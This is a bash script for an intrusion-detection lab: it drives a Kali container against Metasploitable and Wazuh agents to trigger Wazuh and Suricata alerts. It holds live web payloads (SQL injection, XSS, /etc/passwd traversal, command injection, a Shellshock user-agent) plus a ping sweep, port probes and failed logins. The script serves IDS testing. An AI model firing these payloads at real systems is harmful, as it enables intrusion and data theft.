#!/bin/bash
#
# Enhanced Attack Test Script
# Generates security events that will be detected by Wazuh and Suricata
#

echo "=========================================="
echo "  Enhanced IDS Attack Simulation"
echo "=========================================="
echo ""

# Targets
VICTIM="192.168.2.10"
WEB_SERVER="192.168.2.20"
DB_SERVER="192.168.2.21"
FILE_SERVER="192.168.2.22"

echo "Targets:"
echo "  - Metasploitable: $VICTIM"
echo "  - Web Server: $WEB_SERVER"
echo "  - DB Server: $DB_SERVER"
echo "  - File Server: $FILE_SERVER"
echo ""

# Test 1: Network reconnaissance
echo "[Test 1] Network Discovery (Ping Sweep)..."
docker exec attacker-kali bash -c "for i in {10..22}; do timeout 1 ping -c 1 192.168.2.\$i 2>&1 | grep -q 'bytes from' && echo '192.168.2.'\$i' is up'; done"
sleep 2

# Test 2: Port scanning with curl
echo ""
echo "[Test 2] Port Scanning (Common ports)..."
for port in 21 22 23 25 80 443 3306 8080; do
    docker exec attacker-kali timeout 2 bash -c "curl -s telnet://$VICTIM:$port" 2>&1 | head -1
done
sleep 2

# Test 3: HTTP requests to trigger web alerts
echo ""
echo "[Test 3] Suspicious HTTP Requests..."

# SQL Injection attempts
echo "  - Testing SQL injection on Metasploitable..."
docker exec attacker-kali curl -s "http://$VICTIM/mutillidae/index.php?page=user-info.php&username=admin' OR '1'='1&password=pass" > /dev/null
sleep 1

docker exec attacker-kali curl -s "http://$VICTIM/mutillidae/index.php?page=user-info.php&username=admin';DROP TABLE users;--&password=pass" > /dev/null
sleep 1

# XSS attempts
echo "  - Testing XSS attacks..."
docker exec attacker-kali curl -s "http://$VICTIM/mutillidae/index.php?page=dns-lookup.php&target_host=<script>alert('XSS')</script>" > /dev/null
sleep 1

# Directory traversal
echo "  - Testing directory traversal..."
docker exec attacker-kali curl -s "http://$VICTIM/mutillidae/index.php?page=../../../../etc/passwd" > /dev/null
sleep 1

# Command injection
echo "  - Testing command injection..."
docker exec attacker-kali curl -s "http://$VICTIM/mutillidae/index.php?page=dns-lookup.php&target_host=google.com;cat%20/etc/passwd" > /dev/null
sleep 2

# Test 4: Generate SSH connection attempts
echo ""
echo "[Test 4] SSH Connection Attempts..."
docker exec attacker-kali bash -c "timeout 5 nc -zv $VICTIM 22 2>&1 | head -3"
docker exec attacker-kali bash -c "timeout 5 nc -zv $FILE_SERVER 22 2>&1 | head -3"
sleep 2

# Test 5: Generate suspicious file access on agents
echo ""
echo "[Test 5] Generating Suspicious File Activity on Agents..."

# Web server - create/modify files
docker exec agent-web-server bash -c "echo 'Test file modification' > /etc/test-suspicious-file && rm -f /etc/test-suspicious-file"

# DB server - suspicious process
docker exec agent-db-server bash -c "ps aux > /tmp/process-list.txt"

# File server - file integrity test
docker exec agent-file-server bash -c "touch /etc/suspicious-config-$(date +%s)"

sleep 2

# Test 6: Multiple failed login attempts (to trigger brute force detection)
echo ""
echo "[Test 6] Simulating Failed Login Attempts..."
for i in {1..5}; do
    docker exec attacker-kali curl -s -d "username=admin&password=wrongpass$i" "http://$VICTIM/mutillidae/index.php?page=login.php" > /dev/null
    sleep 1
done

# Test 7: User-Agent spoofing
echo ""
echo "[Test 7] Suspicious User-Agent Strings..."
docker exec attacker-kali curl -s -A "sqlmap/1.0" "http://$VICTIM/" > /dev/null
docker exec attacker-kali curl -s -A "Nikto/2.1.5" "http://$VICTIM/" > /dev/null
docker exec attacker-kali curl -s -A "() { :; }; echo vulnerable" "http://$VICTIM/" > /dev/null
sleep 2

# Test 8: Generate logs on web server
echo ""
echo "[Test 8] Generating Web Server Access Logs..."
docker exec attacker-kali bash -c "for i in {1..10}; do curl -s http://$WEB_SERVER/ > /dev/null; done"
sleep 2

# Test 9: Test against file server
echo ""
echo "[Test 9] File Server Connection Tests..."
docker exec attacker-kali bash -c "timeout 3 telnet $FILE_SERVER 22 2>&1 | head -5"
sleep 2

# Test 10: Generate system events on agents
echo ""
echo "[Test 10] Generating System Events on Agents..."
docker exec agent-web-server logger -t security-test "Suspicious activity detected - test event"
docker exec agent-db-server logger -t security-test "Database access attempt - test event"  
docker exec agent-file-server logger -t security-test "Unauthorized file access - test event"

sleep 3

echo ""
echo "=========================================="
echo "  Attack Simulation Completed!"
echo "=========================================="
echo ""
echo "Generated attack patterns:"
echo "  ✓ Network reconnaissance"
echo "  ✓ Port scanning attempts"
echo "  ✓ SQL injection attempts"
echo "  ✓ XSS attacks"
echo "  ✓ Directory traversal"
echo "  ✓ Command injection"
echo "  ✓ Failed authentication attempts"
echo "  ✓ Suspicious user agents"
echo "  ✓ File integrity violations"
echo "  ✓ System log events"
echo ""
echo "Check results:"
echo "  1. Wazuh Dashboard: https://localhost:443"
echo "     Go to 'Security events' to see detected attacks"
echo ""
echo "  2. Check agent alerts:"
echo "     docker exec wazuh-manager /var/ossec/bin/agent_control -l"
echo ""
echo "  3. View recent alerts:"
echo "     docker exec wazuh-manager tail -50 /var/ossec/logs/alerts/alerts.log"
echo ""
echo "  4. Suricata alerts:"
echo "     docker exec suricata-nids tail -50 /var/log/suricata/fast.log"
echo ""
